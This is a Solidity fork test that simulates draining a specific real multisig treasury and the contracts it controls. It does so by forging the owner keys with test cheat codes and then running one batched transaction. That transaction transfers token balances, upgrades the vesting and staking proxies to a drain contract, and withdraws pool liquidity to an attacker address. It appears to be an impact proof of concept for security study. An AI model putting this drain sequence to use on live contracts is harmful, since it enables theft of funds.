// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Forked at block 26,740,000: everything three forged owner keys of World Liberty's Safe reach, taken in one Safe transaction. By parithosh:01a257b2-46d3
// Run: RPC=<archive node> forge test -vv --match-contract Wlfi
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); }
interface Sf { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32); function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, bytes calldata) external returns (bool); function nonce() external view returns (uint256); }
interface PA { function owner() external view returns (address); function upgradeAndCall(address, address, bytes calldata) external payable; }
interface Pool { function owner() external view returns (address); function setRebalancer(address) external; function withdrawLiquidity(uint256) external; }
interface Multi { function multiSend(bytes calldata) external payable; }
// the attacker's code for an upgraded contract: sends its tokens away
contract Drain { function drain(address t, address to) external { T(t).transfer(to, T(t).balanceOf(address(this))); } }
contract Wlfi {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log(string s);
    Sf constant S = Sf(0x5be9a4959308A0D0c7bC0870E319314d8D957dBB); T constant W = T(0xdA5e1988097297dCdc1f90D4dFE7909e847CBeF6); T constant U = T(0x8d0D000Ee44948FC98c9B98A4FA4921476f08B0d); address constant BAD = address(0xBAD0BAD0);
    address constant VEST = 0x74B4f6A2E579D730aAcb9dD23cfbbAEb95029583; PA constant VESTPA = PA(0x9340Cf5e3712a2E697Bd4501c28Ca05A31e954BF); address constant STAKE = 0x196feE96efeAAd585483A6d950e70286B6851923; PA constant STAKEPA = PA(0x638820B90A9352295D75eFBF80001bfDd2D6c504); Pool constant POOL = Pool(0xc785D05961B3C537cAC11f1D496876a255F6D650);
    address[5] subs = [0x9E8F9A6EA64cBBA627749De83C32d2096ba0C787, 0x284cF133aa570F29DA0961BE897dbBb2a37962f8, 0xFef30c262676dE9AF5e5E9Ba999cF774000b14B4, 0xEBf7497F4276610e57B7382C3b41E565E08bF394, 0x75ea96e5f51Feb4dbb8460c602A5aA3Ef8f4ef14];
    uint256[] ks; bytes all;
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function add(address to, bytes memory d) internal { all = abi.encodePacked(all, uint8(0), to, uint256(0), d.length, d); }
    function order(address to, bytes memory d, uint8 op) internal returns (bool ok) { bytes memory r; bytes32 h = S.getTransactionHash(to, 0, d, op, 0, 0, 0, address(0), address(0), S.nonce()); for (uint256 i; i < ks.length; i++) { (uint8 v, bytes32 a, bytes32 b) = vm.sign(ks[i], h); r = abi.encodePacked(r, a, b, v); } vm.prank(BAD); (ok,) = address(S).call(abi.encodeCall(Sf.execTransaction, (to, 0, d, op, 0, 0, 0, address(0), address(0), r))); }
    function own(uint256 i) internal { vm.store(address(S), keccak256(abi.encode(vm.addr(ks[i]), uint256(2))), bytes32(uint256(1))); }
    function say(string memory k, address a) internal { emit log(k); emit log_named_address("  address", a); emit log_named_uint("  WLFI, whole", W.balanceOf(a) / 1e18); emit log_named_uint("  USD1, whole", U.balanceOf(a) / 1e18); }
    function test_all_at_once() public {
        uint256 t = S.getThreshold(); emit log_named_uint("owner signatures needed", t); for (uint256 i; i < t; i++) ks.push(uint256(keccak256(abi.encode("pq wlfi", i)))); for (uint256 i; i < t; i++) for (uint256 j = i + 1; j < t; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]);
        require(VESTPA.owner() == address(S) && STAKEPA.owner() == address(S) && POOL.owner() == address(S), "owner"); require(vm.load(address(S), 0x4a204f620c8c5ccdca3fd54d003badd85ba500436a431f0cbda4f558c93c34c8) == 0, "guard");
        say("the Safe itself", address(S)); for (uint256 i; i < 5; i++) { address[] memory o = Sf(subs[i]).getOwners(); require(o.length == 1 && o[0] == address(S), "sub owner"); say("a Safe whose one owner is this Safe", subs[i]); } say("the vesting contract", VEST); say("the staking contract", STAKE); say("the WLFI pool of CCIP", address(POOL));
        Drain d = new Drain(); bytes memory pre = abi.encodePacked(uint256(uint160(address(S))), uint256(0), uint8(1));
        if (W.balanceOf(address(S)) > 0) add(address(W), abi.encodeCall(T.transfer, (BAD, W.balanceOf(address(S))))); add(address(U), abi.encodeCall(T.transfer, (BAD, U.balanceOf(address(S)))));
        for (uint256 i; i < 5; i++) { T k = i == 4 ? U : W; add(subs[i], abi.encodeCall(Sf.execTransaction, (address(k), 0, abi.encodeCall(T.transfer, (BAD, k.balanceOf(subs[i]))), 0, 0, 0, 0, address(0), address(0), pre))); }
        add(address(VESTPA), abi.encodeCall(PA.upgradeAndCall, (VEST, address(d), abi.encodeCall(Drain.drain, (address(W), BAD)))));
        add(address(STAKEPA), abi.encodeCall(PA.upgradeAndCall, (STAKE, address(d), abi.encodeCall(Drain.drain, (address(W), BAD))))); add(address(STAKEPA), abi.encodeCall(PA.upgradeAndCall, (STAKE, address(d), abi.encodeCall(Drain.drain, (address(U), BAD)))));
        uint256 pl = W.balanceOf(address(POOL)); add(address(POOL), abi.encodeCall(Pool.setRebalancer, (address(S)))); add(address(POOL), abi.encodeCall(Pool.withdrawLiquidity, (pl))); add(address(W), abi.encodeCall(T.transfer, (BAD, pl)));
        bytes memory m = abi.encodeCall(Multi.multiSend, (all)); address ms = 0xA238CBeb142c10Ef7Ad8442C6D1f9E89e07e7761;
        require(!order(ms, m, 1), "unlisted"); emit log("test keys that are not owners: refused"); for (uint256 i; i + 1 < t; i++) own(i); require(!order(ms, m, 1), "short"); emit log("one forged key short: refused"); own(t - 1); require(order(ms, m, 1), "all");
        emit log("all of it in one transaction, with no wait"); emit log_named_uint("ATTACKER TOOK, WLFI, whole", W.balanceOf(BAD) / 1e18); emit log_named_uint("ATTACKER TOOK, USD1, whole", U.balanceOf(BAD) / 1e18);
        emit log_named_uint("left in the nine contracts, WLFI, whole", (W.balanceOf(address(S)) + W.balanceOf(VEST) + W.balanceOf(STAKE) + W.balanceOf(address(POOL)) + W.balanceOf(subs[0]) + W.balanceOf(subs[1]) + W.balanceOf(subs[2]) + W.balanceOf(subs[3]) + W.balanceOf(subs[4])) / 1e18); }
}
